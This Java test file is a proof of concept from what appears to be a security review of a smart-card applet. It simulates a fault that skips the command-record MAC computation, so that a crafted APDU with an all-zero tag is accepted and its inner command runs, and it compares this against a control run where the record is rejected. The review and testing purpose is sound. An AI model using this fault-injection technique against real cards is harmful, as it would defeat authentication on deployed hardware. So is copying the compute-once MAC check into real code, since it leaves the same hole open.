// SPDX-FileCopyrightText: 2026 QuantX
// SPDX-License-Identifier: AGPL-3.0-or-later
package org.qntx.card.review4;

import static org.junit.jupiter.api.Assertions.assertEquals;

import java.util.Arrays;
import java.util.Map;
import org.junit.jupiter.api.Test;
import org.qntx.card.sim.Agent;
import org.qntx.card.sim.Fault;

/**
 * PoC-3 for finding R4-04 (informational): the command-record tag of §8.3 is computed once by
 * {@code cm.sign} into scratch and compared twice — a skipped {@code Signature.sign} leaves the
 * comparison buffer as all zeros, so a record with an all-zero tag passes the MAC gate and its
 * inner command is dispatched. The control run shows the same record rejected with 6982 and the
 * session torn down.
 *
 * <p>This test asserts the CURRENT faulty behaviour; invert after the fix. Child-JVM run with the
 * repository's {@code sites} weave; the parent asserts on the child's {@code KEY=value} lines.
 */
final class RecordMacOnceTest {

    private static final byte[] SEED =
            H4.unhex(
                    "b9a2c8f1dbc1f834743189d1f6fb56c19459f64e27a423b39a3300dcf6be9a168a43a5609a6c464782e26649237b7b7378fb53064c412a45a6fe8595a1905119");
    private static final byte[] ACCESS_HASH =
            H4.unhex("10410fb4438a9b3b7ca2e5f6a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1");

    @Test
    void skippedMacAcceptsZeroTag() throws Exception {
        Poc4.ChildOut r = Poc4.child(RecordMacOnceTest.class);
        Poc4.saveEvidence(getClass().getSimpleName(), r.out());
        Map<String, String> v = r.values();
        assertEquals(0, r.exit(), r.out());
        assertEquals("6982", v.get("CONTROL_SW"), r.out());
        assertEquals("false", v.get("CONTROL_OPEN_AFTER"), r.out());
        assertEquals("9000", v.get("SW"), r.out());
        assertEquals("9000", v.get("INNER_SW"), r.out());
        // the crafted record WAS accepted (inner command dispatched — the release); the session is
        // still torn by the next probe, because the skipped cm.sign left the CMAC engine
        // mid-message: the probe's tag is checked against a MAC state polluted with the crafted
        // record's ciphertext, so no correctly-MACed record can pass and the card throws 6982
        assertEquals("6982", v.get("PROBE_SW"), r.out());
        assertEquals("false", v.get("OPEN_AFTER"), r.out());
    }

    public static void main(String[] args) {
        // the Signature.sign of cm in Session.unwrap — the command-record MAC (§8.3 step 4)
        Poc4.Site site =
                Poc4.site(
                        "org.qntx.card.Session",
                        "unwrap",
                        "javacard/security/Signature",
                        "sign",
                        1);
        System.out.println("SITE_WEAVING=" + Agent.siteWeaving());
        System.out.println("SITE=" + site.key());
        System.out.println("SITE_TARGET=" + site.target());

        // control: the zero-tagged record without a fault → 6982 and the session is dead
        run(false, null);
        // the fault: the same record under one skipped cm.sign
        run(true, site);
    }

    private static void run(boolean fault, Poc4.Site site) {
        String p = fault ? "" : "CONTROL_";
        Ca4 ca = Ca4.generate();
        SimTransport tx = new SimTransport(H4.unhex("d1010c5402656e716e74782063617264"));
        Card4 card = new Card4(tx);
        card.select();
        card.factoryInit();
        card.personalize(ca);
        Session4 s = new Session4(tx);
        s.open(ca.publicKey());
        Session4.R4 create = s.create(0x01, H4.cat(ACCESS_HASH, SEED));
        System.out.println(p + "SETUP_CREATE_SW=" + String.format("%04x", create.sw()));

        if (fault) Fault.armSite(site.key(), 1, Fault.SITE_SKIP);
        // a SESSION APDU whose record is 16 bytes of a validly encrypted inner command
        // (STATUS) ‖ an all-zero tag (Lc = 24): only the tag check stands in the way
        byte[] apdu = Session4.wrapRecord(s.kce(), s.kcm(), s.ctr(), new byte[] {0x20, 0x00, 0x00});
        Arrays.fill(apdu, 5 + 16, 5 + 24, (byte) 0x00);
        byte[] raw = tx.transmit(apdu);
        int sw = Card4.sw(raw);
        System.out.println(p + "SW=" + String.format("%04x", sw));
        if (sw == 0x9000) {
            byte[] body = Arrays.copyOf(raw, raw.length - 2);
            byte[] inner = Session4.unwrapRecord(s.kre(), s.krm(), s.ctr(), body);
            if (inner != null && inner.length >= 2) {
                System.out.println(
                        p
                                + "INNER_SW="
                                + String.format(
                                        "%02x%02x",
                                        inner[inner.length - 2] & 0xFF,
                                        inner[inner.length - 1] & 0xFF));
                System.out.println(
                        p + "INNER_DATA=" + H4.hex(Arrays.copyOf(inner, inner.length - 2)));
            }
        }
        // is the session still open? a proper record at the next counter answers it
        int next = (s.ctr() + (sw == 0x9000 ? 1 : 0)) & 0xFFFF;
        byte[] probe = Session4.wrapRecord(s.kce(), s.kcm(), next, new byte[] {0x20, 0x00, 0x00});
        byte[] pr = tx.transmit(probe);
        int psw = Card4.sw(pr);
        System.out.println(p + "PROBE_SW=" + String.format("%04x", psw));
        System.out.println(p + "OPEN_AFTER=" + (psw == 0x9000));
    }
}
